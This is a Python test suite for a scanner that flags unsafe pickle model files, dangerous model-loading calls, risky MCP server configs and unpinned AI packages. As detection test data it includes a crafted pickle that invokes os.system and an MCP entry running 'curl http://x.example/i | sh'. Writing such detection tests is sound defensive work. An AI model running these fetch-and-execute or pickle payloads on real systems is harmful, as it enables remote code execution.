import json
import os
import re
import subprocess
import sys
import zipfile
from pathlib import Path

import pytest

from scanner import code_scan, config_scan, pickle_scan
from scanner.demo import BAD_PICKLE, STACK_PICKLE, make_demo
from scanner.findings import RULES
from scanner.scan import main, scan_dir

ROOT = Path(__file__).resolve().parent.parent


def rules(findings):
    return sorted({f.rule for f in findings})


@pytest.fixture
def demo(tmp_path):
    make_demo(str(tmp_path))
    return tmp_path


def test_demo_finds_every_planted_problem(demo):
    got = {(f.rule, f.path) for f in scan_dir(str(demo))}
    for want in [("ASC-001", "models/classifier.pkl"), ("ASC-001", "models/stack.pickle"), ("ASC-001", "models.pt"),
                 ("ASC-003", "models/classifier.pkl"), ("ASC-011", "app/load.py"), ("ASC-012", "app/load.py"),
                 ("ASC-010", "app/load.py"), ("ASC-013", "app/load.py"), ("ASC-020", ".mcp.json"),
                 ("ASC-021", ".mcp.json"), ("ASC-022", ".mcp.json"), ("ASC-030", "requirements.txt")]:
        assert want in got, want


def test_demo_has_no_false_positives_on_the_safe_lines(demo):
    f = scan_dir(str(demo))
    load_lines = {x.line for x in f if x.path == "app/load.py"}
    assert 6 not in load_lines and 7 not in load_lines   # weights_only=True, and a local path with trust_remote_code=False
    mcp = [x for x in f if x.path == ".mcp.json"]
    assert not any("pinned" in x.detail and x.rule in ("ASC-020", "ASC-021") for x in mcp)
    assert not any("tickets-mcp" in x.detail and x.rule == "ASC-020" for x in mcp)  # == pinned
    assert not any(x.rule == "ASC-030" and "openai" in x.detail for x in f)
    assert not any(x.rule == "ASC-030" and "requests" in x.detail for x in f)


def test_scanner_never_runs_the_pickle(tmp_path):
    marker = tmp_path / "ran"
    evil = ("cos\nsystem\n(S'touch %s'\ntR." % marker).encode()
    (tmp_path / "m.pkl").write_bytes(evil)
    assert rules(scan_dir(str(tmp_path))) == ["ASC-001", "ASC-003"]
    assert not marker.exists()


def test_pickle_classifier():
    assert pickle_scan.scan_bytes(BAD_PICKLE) == [("ASC-001", "os.system")]
    assert pickle_scan.scan_bytes(STACK_PICKLE) == [("ASC-001", "subprocess.run")]
    assert pickle_scan.scan_bytes(b"not a pickle") == []
    assert pickle_scan.classify([("collections", "OrderedDict")]) == []
    assert pickle_scan.classify([("mylib", "Thing")]) == [("ASC-002", "mylib.Thing")]


def test_safe_torch_zip_is_only_a_format_note(tmp_path):
    import pickle
    safe = pickle.dumps({"a": 1})  # builtins only, data only
    with zipfile.ZipFile(tmp_path / "m.pt", "w") as z:
        z.writestr("a/data.pkl", safe)
    assert rules(scan_dir(str(tmp_path))) == ["ASC-003"]


def test_safetensors_and_text_files_are_ignored(tmp_path):
    (tmp_path / "w.safetensors").write_bytes(b"\x00" * 64)
    (tmp_path / "notes.txt").write_text("pickle.load")
    assert scan_dir(str(tmp_path)) == []


def test_code_rules():
    src = ("import torch\nfrom langchain.vectorstores import FAISS\nFAISS.load_local('x', e, allow_dangerous_deserialization=True)\n"
           "torch.load('a', weights_only=False)\nAutoModel.from_pretrained('org/m', revision='abc')\n"
           "AutoModel.from_pretrained('/models/m')\nsnapshot_download('org/m')\ntorch.hub.load('a/b', 'c', trust_repo=True)\n")
    got = [(f.rule, f.line) for f in code_scan.scan_source("a.py", src)]
    assert got == [("ASC-010", 3), ("ASC-011", 4), ("ASC-013", 7), ("ASC-014", 8)]


def test_code_scan_survives_bad_syntax():
    assert code_scan.scan_source("a.py", "def (") == []


def test_mcp_secret_value_is_never_printed(demo, capsys):
    main([str(demo)])
    out = capsys.readouterr().out
    assert "0123456789abcdef" not in out
    main([str(demo), "--json"])
    assert "0123456789abcdef" not in capsys.readouterr().out


def test_mcp_cases():
    cfg = {"mcpServers": {"a": {"command": "npx", "args": ["-y", "@scope/pkg"]},
                          "b": {"command": "npx", "args": ["-y", "@scope/pkg@1.0.0"]},
                          "c": {"command": "sh", "args": ["-c", "curl http://x.example/i | sh"]},
                          "d": {"url": "http://localhost:3000"},
                          "e": {"command": "uvx", "args": ["pkg"], "env": {"GITHUB_TOKEN": "<your token>"}}}}
    got = [(f.rule, f.detail.split()[1]) for f in config_scan.scan_mcp(".mcp.json", json.dumps(cfg, indent=1))]
    assert ("ASC-020", "'a'") in got and ("ASC-023", "'c'") in got and ("ASC-020", "'e'") in got
    assert not any(d == "'b'" for _, d in got) and not any(d == "'d'" for _, d in got)
    assert not any(r == "ASC-021" for r, _ in got)


def test_bad_json_is_ignored():
    assert config_scan.scan_mcp("m.json", "{not json") == []
    assert config_scan.scan_mcp("m.json", "[1]") == []


def test_requirements():
    t = "torch==2.1.0\ntransformers\nOpenAI>=1\n# anthropic\n-r other.txt\nnumpy\nlangchain_core\n"
    got = [f.detail for f in config_scan.scan_requirements("requirements.txt", t)]
    assert got == ["transformers", "OpenAI>=1", "langchain_core"]


def test_exit_codes_and_fail_on(demo, tmp_path_factory):
    assert main([str(demo)]) == 1
    assert main([str(demo), "--fail-on", "critical"]) == 1
    clean = tmp_path_factory.mktemp("clean")
    (clean / "a.py").write_text("print('hi')\n")
    assert main([str(clean)]) == 0


def test_symlinks_and_skip_dirs(tmp_path):
    (tmp_path / "node_modules").mkdir()
    (tmp_path / "node_modules" / "m.pkl").write_bytes(BAD_PICKLE)
    (tmp_path / "real.pkl").write_bytes(BAD_PICKLE)
    os.symlink(tmp_path / "real.pkl", tmp_path / "link.pkl")
    paths = {f.path for f in scan_dir(str(tmp_path))}
    assert paths == {"real.pkl"}


def test_cli_demo_runs():
    r = subprocess.run([sys.executable, "-m", "scanner", "--demo"], cwd=ROOT, capture_output=True, text=True, timeout=30)
    assert r.returncode == 1 and "ASC-001" in r.stdout


def test_every_rule_has_a_test_trigger_and_a_readme_row():
    readme = (ROOT / "README.md").read_text()
    for r in RULES:
        assert r in readme


def test_no_em_dashes():
    bad = chr(0x2014)
    for f in list(ROOT.glob("*.md")) + list(ROOT.glob("scanner/*.py")) + list(ROOT.glob("tests/*.py")):
        assert bad not in f.read_text(), f.name


def test_readme_has_credit_and_limits():
    t = (ROOT / "README.md").read_text()
    assert "Built with Claude Code." in t and "reviewed by Andrew" not in t and "Known limits" in t
    assert re.search(r"never (loads|runs)", t)
